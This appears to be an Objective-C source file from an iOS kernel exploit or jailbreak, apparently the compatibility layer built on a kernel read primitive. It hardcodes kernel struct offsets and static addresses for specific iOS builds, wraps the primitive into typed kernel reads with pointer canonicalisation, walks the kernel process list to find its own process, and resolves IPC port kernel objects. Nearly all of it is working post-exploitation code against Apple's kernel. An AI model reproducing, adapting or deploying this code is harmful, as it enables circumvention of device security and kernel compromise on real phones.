#import "rc_compat.h"
#import <fcntl.h>
#import <unistd.h>

// 24B156 static address of allproc (kernel __DATA).  Runtime address is
// static + slide.  Obtained from the XPF-resolved symbol table on device:
// runtime 0xfffffff050758200 - slide 0x45a98000 = 0xfffffff00acc0200.
#define RC_ALLPROC_STATIC 0xfffffff00acc0200ULL

// iPhone15,2 / 24B119: static kernproc pointer slot (verified live by the
// KERNEL PEEK and REMOTE CALL PREFLIGHT runs).  kernproc.p_list.le_prev walks
// backwards through allproc; no static allproc address is known for 24B119.
#define RC_KERNPROC_SLOT_24B119 0xfffffff007c6f380ULL

// 39-bit kernel VA canonicalization used across the exploit (data-PAC bits
// live above bit 38).
#define RC_KPTR_MASK 0x7FFFFFFFFFULL
#define RC_KPTR_HIGH 0xFFFFFF8000000000ULL

rc_system_info_t gSystemInfo;

static BOOL RCKernelPtr(uint64_t v)
{
    if (!v || (v >> 48) != 0xffff) return NO;
    uint64_t top = v >> 32;
    return top >= 0xffffffc0 && top <= 0xfffffff0;
}

void rc_compat_init(uint64_t slide)
{
    memset(&gSystemInfo, 0, sizeof(gSystemInfo));
    gSystemInfo.kernelConstant.slide = slide;
#if defined(RC_TARGET_24B119)
    gSystemInfo.kernelSymbol.allproc = 0;
#else
    gSystemInfo.kernelSymbol.allproc = RC_ALLPROC_STATIC;
#endif

    // struct proc (24B156; task = proc + sizeof(proc) since iOS 16)
    gSystemInfo.kernelStruct.proc.pid = 0x60;
    gSystemInfo.kernelStruct.proc.struct_size = 0x768;

    // struct task
    gSystemInfo.kernelStruct.task.itk_space = 0x310;
    gSystemInfo.kernelStruct.task.map = 0x28;
    gSystemInfo.kernelStruct.task.threads = 0x50;
#if defined(RC_TARGET_24B119)
    gSystemInfo.kernelStruct.task.exc_guard = 0x614;
#else
    gSystemInfo.kernelStruct.task.exc_guard = 0x5ec;
#endif

    // struct _vm_map / pmap
    gSystemInfo.kernelStruct.vm_map.pmap = 0x58;
    gSystemInfo.kernelStruct.pmap.ttep = 0x08;

    // IPC object path (27.2.1): space.is_table 0x48 (SMR), entry ie_object 0,
    // entry stride 0x18, port.ip_kobject 0x50; name index = name >> 8.
    gSystemInfo.kernelStruct.ipc_space.table = 0x48;
    gSystemInfo.kernelStruct.ipc_entry.object = 0x00;
    gSystemInfo.kernelStruct.ipc_entry.struct_size = 0x18;
    gSystemInfo.kernelStruct.ipc_port.kobject = 0x50;
}

int kreadbuf(uint64_t va, void *out, size_t len)
{
    return krw_kreadbuf(va, out, len);
}

uint64_t kread64(uint64_t va)
{
    uint64_t v = 0;
    krw_kreadbuf(va, &v, sizeof(v));
    return v;
}

uint32_t kread32(uint64_t va)
{
    uint32_t v = 0;
    krw_kreadbuf(va, &v, sizeof(v));
    return v;
}

uint8_t kread8(uint64_t va)
{
    uint8_t v = 0;
    krw_kreadbuf(va, &v, sizeof(v));
    return v;
}

uint16_t kread16(uint64_t va)
{
    uint16_t v = 0;
    krw_kreadbuf(va, &v, sizeof(v));
    return v;
}

uint64_t kread_ptr(uint64_t va)
{
    uint64_t v = kread64(va);
    if (!v) return 0;
    return (v & RC_KPTR_MASK) | RC_KPTR_HIGH;
}

// SMR (safe memory reclamation) pointer reconstruction, matching the kernel's
// two tag bits above the 39-bit VA: bits = smrBase << (62 - T1SZ_BOOT) with
// smrBase = 2 (iOS 16.3+) and T1SZ_BOOT = 25.
uint64_t kread_smrptr(uint64_t va)
{
    uint64_t value = kread_ptr(va);
    const uint64_t bits = 2ULL << 37;
    uint64_t case1 = 0xFFFFFFFFFFFFC000ULL & ~bits;
    uint64_t case2 = 0xFFFFFFFFFFFFFFE0ULL & ~bits;
    if ((value & bits) == 0) {
        if (value) value = (value & case1) | bits;
    } else {
        value = (value & case2) | bits;
    }
    return value;
}

// The app has no page-table walk; kread/kwrite report unmapped addresses
// themselves.  Keep the call sites' canonical-range guard meaningful.
uint64_t kvtophys(uint64_t va)
{
    return RCKernelPtr(va) ? va : 0;
}

uint64_t proc_task(uint64_t proc)
{
    if (!proc) return 0;
    return proc + ksizeof(proc);
}

// Our own proc is near the HEAD of allproc (LIST_INSERT_HEAD), so this walk is
// short.  A single 8-byte-aligned read covers p_list.le_next (0x0) and p_pid
// (0x60); retries absorb transient carrier failures.
static BOOL RCReadChecked64(uint64_t va, uint64_t *out)
{
    uint64_t v = 0;
    if (krw_kreadbuf(va, &v, 8) != 0) return NO;
    *out = v;
    return YES;
}

static BOOL RCReadChecked32(uint64_t va, uint32_t *out)
{
    uint32_t v = 0;
    if (krw_kreadbuf(va, &v, 4) != 0) return NO;
    *out = v;
    return YES;
}

static uint64_t RCCanon(uint64_t v)
{
    return (v & RC_KPTR_MASK) | RC_KPTR_HIGH;
}

uint64_t rc_kernproc(void)
{
#if defined(RC_TARGET_24B119)
    uint64_t raw = 0;
    uint64_t slot = RC_KERNPROC_SLOT_24B119 +
        gSystemInfo.kernelConstant.slide;
    RCLogLine([NSString stringWithFormat:@"[rc] proc_self: kernproc slot=%#llx", slot]);
    if (!RCReadChecked64(slot, &raw)) {
        RCLogLine(@"[rc] proc_self: kernproc slot read FAILED");
        return 0;
    }
    RCLogLine([NSString stringWithFormat:@"[rc] proc_self: kernproc raw=%#llx", raw]);
    uint64_t p = RCCanon(raw);
    return RCKernelPtr(p) ? p : 0;
#else
    return 0;
#endif
}

uint64_t proc_self(void)
{
    static uint64_t cached = 0;
    if (cached) return cached;
    uint32_t want = (uint32_t)getpid();
#if defined(RC_TARGET_24B119)
    // No static allproc for 24B119.  Walk kernproc's le_prev chain backwards
    // exactly like the read-only preflight: every read is status-checked and
    // every pointer canonicalized before dereference.  Unchecked reads returned
    // garbage bytes on a transient KRW failure and dereferencing that pointer
    // took the kernel down inside this walk.
    uint64_t kp = rc_kernproc();
    if (!kp) {
        RCLogLine(@"[rc] proc_self: kernproc=0");
        return 0;
    }
    RCLogLine([NSString stringWithFormat:@"[rc] proc_self: kernproc=%#llx", kp]);
    uint32_t kpPid = 0;
    BOOL kpPidOk = RCReadChecked32(kp + 0x60, &kpPid);
    RCLogLine([NSString stringWithFormat:@"[rc] proc_self: kernproc pid ok=%d pid=%u", kpPidOk, kpPid]);
    if (!kpPidOk || kpPid != 0) return 0;
    uint64_t cur119 = kp;
    for (int i = 0; i < 4096; i++) {
        uint64_t prevRaw = 0, nextRaw = 0;
        if (!RCReadChecked64(cur119 + 8, &prevRaw)) {
            RCLogLine([NSString stringWithFormat:@"[rc] proc_self: step %d le_prev read FAILED", i]);
            return 0;
        }
        uint64_t prev = RCCanon(prevRaw);
        if (!RCKernelPtr(prev)) {
            RCLogLine([NSString stringWithFormat:@"[rc] proc_self: step %d invalid prev=%#llx", i, prev]);
            return 0;
        }
        if (!RCReadChecked64(prev, &nextRaw)) {
            RCLogLine([NSString stringWithFormat:@"[rc] proc_self: step %d prev.le_next read FAILED prev=%#llx", i, prev]);
            return 0;
        }
        if (RCCanon(nextRaw) != cur119) {
            RCLogLine([NSString stringWithFormat:@"[rc] proc_self: step %d le_next mismatch next=%#llx cur=%#llx", i, RCCanon(nextRaw), cur119]);
            return 0;
        }
        uint32_t pid = 0;
        if (!RCReadChecked32(prev + 0x60, &pid)) {
            RCLogLine([NSString stringWithFormat:@"[rc] proc_self: step %d pid read FAILED prev=%#llx", i, prev]);
            return 0;
        }
        if ((i & 31) == 0) {
            RCLogLine([NSString stringWithFormat:@"[rc] proc_self: step %d prev=%#llx pid=%u", i, prev, pid]);
        }
        if (pid == want) {
            cached = prev;
            RCLogLine([NSString stringWithFormat:@"[rc] proc_self: found self=%#llx at step %d", prev, i]);
            return cached;
        }
        if (pid == 0 || pid > 200000) {
            RCLogLine([NSString stringWithFormat:@"[rc] proc_self: chain end step %d pid=%u", i, pid]);
            return 0;
        }
        cur119 = prev;
    }
    return 0;
#endif
    uint64_t allproc = ksymbol(allproc);
    if (!allproc) return 0;
    uint64_t cur = kread_ptr(allproc);
    for (int i = 0; cur && i < 4096; i++) {
        uint8_t buf[0x68];
        BOOL got = NO;
        for (int t = 0; t < 3 && !got; t++) {
            got = kreadbuf(cur, buf, sizeof(buf)) == 0;
            if (!got) usleep(50000);
        }
        if (!got) break;
        uint64_t next = 0;
        memcpy(&next, buf, 8);
        uint32_t pid = 0;
        memcpy(&pid, buf + gSystemInfo.kernelStruct.proc.pid, 4);
        if (pid == want) {
            cached = cur;
            return cached;
        }
        if (!next || next == cur) break;
        cur = next;
    }
    return 0;
}

uint64_t task_self(void)
{
    return proc_task(proc_self());
}

uint64_t task_get_ipc_port_object(uint64_t task, mach_port_t port)
{
    if (!task || port == MACH_PORT_NULL) return 0;
    uint64_t space = kread_ptr(task + koffsetof(task, itk_space));
    if (!RCKernelPtr(space)) return 0;
    uint64_t table = kread_smrptr(space + koffsetof(ipc_space, table));
    if (!RCKernelPtr(table)) return 0;
    uint64_t entry = table +
        ksizeof(ipc_entry) * ((uint64_t)(uint32_t)port >> 8);
    uint64_t object = kread_ptr(entry + koffsetof(ipc_entry, object));
    if (!RCKernelPtr(object)) return 0;
    return object;
}

uint64_t task_get_ipc_port_kobject(uint64_t task, mach_port_t port)
{
    uint64_t object = task_get_ipc_port_object(task, port);
    if (!object) return 0;
    return kread_ptr(object + koffsetof(ipc_port, kobject));
}

void jbinfo_initialize_boot_constants(void) {}
void libjailbreak_translation_init(void) {}

static NSFileHandle *gRCLogHandle;

static NSString *RCLogPath(void)
{
    return [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/rc-self-test.log"];
}

void RCResetLog(void)
{
    gRCLogHandle = nil;
    [NSFileManager.defaultManager createFileAtPath:RCLogPath()
                                          contents:nil
                                        attributes:nil];
}

void RCLogLine(NSString *line)
{
    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    if (!data.length) return;
    int fd = open(RCLogPath().fileSystemRepresentation,
                  O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0) return;
    const uint8_t *bytes = (const uint8_t *)data.bytes;
    size_t remaining = data.length;
    while (remaining > 0) {
        ssize_t n = write(fd, bytes, remaining);
        if (n <= 0) break;
        bytes += n;
        remaining -= (size_t)n;
    }
    fsync(fd);
    close(fd);
}
